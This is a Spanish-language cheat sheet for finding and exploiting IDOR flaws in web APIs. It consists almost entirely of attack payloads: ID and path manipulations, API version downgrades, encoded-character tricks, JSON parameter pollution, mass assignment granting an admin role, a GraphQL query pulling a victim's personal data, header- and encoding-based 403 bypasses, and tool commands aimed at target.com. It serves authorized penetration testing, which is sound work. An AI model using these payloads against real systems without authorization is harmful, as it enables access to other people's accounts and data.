# Cheatsheet IDOR

**Categoría:** Insecure Direct Object Reference

> [!tip]- Referencia rápida
> - El IDOR existe porque la capa que autoriza y la capa que procesa interpretan el input diferente
> - Encoded space (`%20`) es la técnica con mayor ratio de éxito según investigaciones
> - Siempre probar version downgrade de API: v5 → v4 → v3 → v2 → v1
> - UUID v1 es predecible si conoces timestamp aproximado — solo v4 tiene alta entropía
> - Buscar IDs filtrados en otras respuestas API, Referrer headers y signup flows

## Técnicas de bajo ruido

| Técnica | Payload |
|---|---|
| Trailing slash | `/api/v5/users/99/` |
| Double slash | `/api/v5//users//99` |
| Subpath variants (probar `/details`, `/info`, `/summary`, `/export`) | `/api/v5/users/99/profile` |
| Query param vs path (diferentes code paths de parsing) | `/users?id=99` |
| Multi-ID filter (list endpoints suelen tener menos protección) | `?ids[]=100&ids[]=99` |

## Version downgrade y formato

| Técnica | Payload |
|---|---|
| API version downgrade (versiones antiguas pueden no tener ACL modernos) | `/api/v2/users/99` |
| Type confusion — string | `/users/"99"` |
| Leading zeros | `/users/099` |
| Hexadecimal (0x63 = 99) | `/users/0x63` |
| **Encoded space** (más exitoso — mayor ratio real) | `/users/99%20` |
| Null byte | `/users/99%00` |
| Composite (version downgrade + encoded space + trailing slash) | `/api/v2/users/99%20/` |

> [!bug]- Manipulación de parámetros
> **JSON parameter pollution** — backend puede tomar el segundo valor
> ```json
> {"userid":1234,"userid":2542}
> ```
> **Wrap ID con array**
> ```json
> {"userid":[123]}
> ```
> **Wrap ID con objeto**
> ```json
> {"userid":{"userid":123}}
> ```
> **Mass assignment — role**
> ```json
> {"username":"test","role":"admin","isVerified":true}
> ```
> **GraphQL IDOR**
> ```graphql
> query { user(id: "victim-id") { email role personalData } }
> ```
> **Type confusion (object ID swap)** — sustituir tipo de ID esperado por otro tipo
> ```
> page_id=USER_ID
> ```

> [!danger]- Bypass 403 con headers
> | Header | Payload |
> |---|---|
> | X-Original-URL | `X-Original-URL: /api/v5/admin/100` |
> | X-Forwarded-For | `X-Forwarded-For: 127.0.0.1` |
> | X-Custom-IP-Authorization | `X-Custom-IP-Authorization: 127.0.0.1` |
> | X-Rewrite-URL | `X-Rewrite-URL: /admin` |
> | X-HTTP-Method-Override (cambiar método HTTP vía header) | `X-HTTP-Method-Override: PUT` |

> [!danger]- Bypass 403 con URL encoding
> | Técnica | Payload |
> |---|---|
> | Path con punto | `/admin/.` |
> | Path con punto-coma | `/admin;/` |
> | Path con doble encoding | `/admin%252f` |
> | Path con `%2e` | `/%2e/admin` |
> | Path con null byte | `/admin%00.json` |
> | Case manipulation | `/ADMIN` |
> | Path traversal y vuelta | `/admin/./../../admin` |

## Herramientas

> [!example]- Autorize (Burp)
> Extensión de Burp que detecta IDOR automáticamente comparando sesiones
> ```
> Burp Suite > Extensions > Autorize > Configure cookies
> ```

> [!example]- bypass-403
> Prueba automáticamente múltiples técnicas de bypass 403
> ```bash
> python3 bypass-403.py https://target.com/admin
> ```

> [!example]- Arjun
> Descubre parámetros HTTP ocultos en endpoints API
> ```bash
> arjun -u https://target.com/api/endpoint
> ```

